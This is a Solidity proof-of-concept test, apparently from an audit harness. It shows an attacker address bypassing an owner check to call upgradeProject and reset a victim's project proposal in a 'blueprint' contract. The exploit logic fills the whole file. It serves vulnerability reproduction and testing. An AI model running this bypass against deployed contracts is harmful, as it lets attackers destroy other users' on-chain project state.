// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        _attacker(attacker);

        bytes32 pid = keccak256("victim-project-l05");

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(
            pid,
            "base64RecParam",
            "https://server.example"
        );

        (, bytes32 beforeProposal, ) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "proposal not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal, ) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "project not reset");
    }
}
